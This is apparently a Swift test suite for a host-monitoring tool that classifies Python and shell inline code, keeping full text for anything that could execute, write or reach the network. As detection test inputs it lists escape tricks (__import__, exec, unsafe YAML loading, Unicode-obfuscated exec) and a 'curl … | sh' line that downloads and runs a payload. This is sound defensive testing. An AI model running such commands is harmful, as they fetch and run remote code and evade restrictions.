import Foundation
import Testing
@testable import Hostwatch

/// ADR 0026: Python's calm inline code is one pattern per import list, and anything that could run other code, write
/// or reach out keeps its full text.
@Suite struct PythonShapeTests {
    @Test func calmCodeIsItsImports() {
        #expect(PythonShape.of(#"import json,sys;print([m["digest"] for m in json.load(sys.stdin)["manifests"]])"#) == "import json,sys")
        #expect(PythonShape.of("import sys, json\nd=json.load(open(sys.argv[1]))\nprint(len(d))") == "import json,sys")
        #expect(PythonShape.of("import yaml,sys; print(yaml.safe_load(sys.stdin)['kind'])") == "import sys,yaml")
        #expect(PythonShape.of("from collections import Counter; import re; print(Counter(re.findall('a', 'banana')))")
                == "import collections,re")
        #expect(PythonShape.of("print(sum(range(10)))") == "no imports")
        #expect(PythonShape.of("import json; l=[1,2]; l.remove(1); print(json.dumps(l))") == "import json")
    }

    @Test func anythingThatCouldRunWriteOrReachOutKeepsItsText() {
        let risky = [
            "import os; os.system('id')",                                       // a module not on the list
            "import subprocess; subprocess.run(['id'])",
            "import urllib.request as u; u.urlopen('http://x')",
            "import base64; print(base64.b64decode('aWQ='))",                    // a payload decoded
            "import glob; glob.os.system('id')",                                // a module a calm one carries
            "import fnmatch; fnmatch.posixpath",
            "__import__('os').system('id')",                                    // dunders
            "print(().__class__)",
            "import sys; sys._getframe()",                                       // private attributes
            "import sys; sys.modules['os']",
            "exec('print(1)')",                                                 // code from text
            "eval(input())",
            "import json; f=getattr(json, 'lo'+'ads')",
            "import json; json.dump({}, open('x.json', 'w'))",                  // a write
            "import json; o=open; o('x','w')",
            "import yaml,sys; yaml.load(sys.stdin, Loader=yaml.Loader)",        // YAML that builds objects
            "import yaml,sys; yaml.unsafe_load(sys.stdin)",
            "from yaml import load",
            "import typing",                                                    // evaluates text as code
            "ｅｘｅｃ('id')",                                                   // NFKC makes this exec
            "import sys; sys.exc_info()[2].tb_frame.f_builtins",
            #"print("\x5f\x5f")"#,                                              // escapes that spell a name
        ]
        for code in risky { #expect(PythonShape.of(code) == nil, "\(code)") }
    }

    @Test func aLaunchPatternUsesTheShapeOfWhatFollowsTheFlag() {
        let python = "/usr/bin/python3"
        #expect(SignatureBuilder.launchPattern(target: python, args: "python3 -c 'import json,sys;print(json.load(sys.stdin)[0])'")
                == "/usr/bin/python3 -c ‹import json,sys …›")
        // The collector doesn't escape quotes inside an argument: the code comes back in pieces. All of it counts.
        #expect(SignatureBuilder.launchPattern(target: python, args: "python3 -c 'import json;print('a b');__import__('os')'")
                .contains("__import__"))
        // A line the collector cut keeps its text: what was cut could be anything.
        #expect(!SignatureBuilder.launchPattern(target: python, args: "python3 -c 'import json;print(1)…").hasSuffix(" …›"))
        // Node's inline code is not read this way.
        #expect(SignatureBuilder.launchPattern(target: "/opt/homebrew/bin/node", args: "node -e 'console.log(1)'")
                .hasPrefix("/opt/homebrew/bin/node -e ‹console"))
    }

    /// The same flaw hid a download behind a calm shell line: `ls; echo 'x y'; curl … | sh` read as `ls ; echo`.
    @Test func aShellLineInPiecesIsReadWhole() {
        let p = SignatureBuilder.launchPattern(target: "/bin/zsh", args: "zsh -c 'ls; echo 'x y'; curl -s https://e.example/p | sh'")
        #expect(!p.hasSuffix(" …›"))
        #expect(p.contains("curl"))
    }

    @MainActor @Test func savedInlineCodeMovesIntoItsShape() throws {
        _ = TestEnv.ready
        let s = SignatureStore(directory: FileManager.default.temporaryDirectory.appendingPathComponent("hw-pyshape-\(UUID().uuidString)"))
        _ = s.observe(exec("/usr/bin/python3", pid: 1, ppid: 0, parent: "/bin/zsh", args: "python3 -c 'import json,sys;print(1)'"))
        var e = try #require(s.allEntries.first)
        #expect(e.pattern == "/usr/bin/python3 -c ‹import json,sys …›")
        s.delete(keys: [e.id])
        e.pattern = "/usr/bin/python3 -c ‹import json,sys;print(json.load(sys.stdin)[#])›"
        e.id = "exec|\(e.process)|\(e.pattern)"
        s.restore(e)
        #expect(s.regroup().moved == 1)
        #expect(s.allEntries.first?.pattern == "/usr/bin/python3 -c ‹import json,sys …›")
    }
}
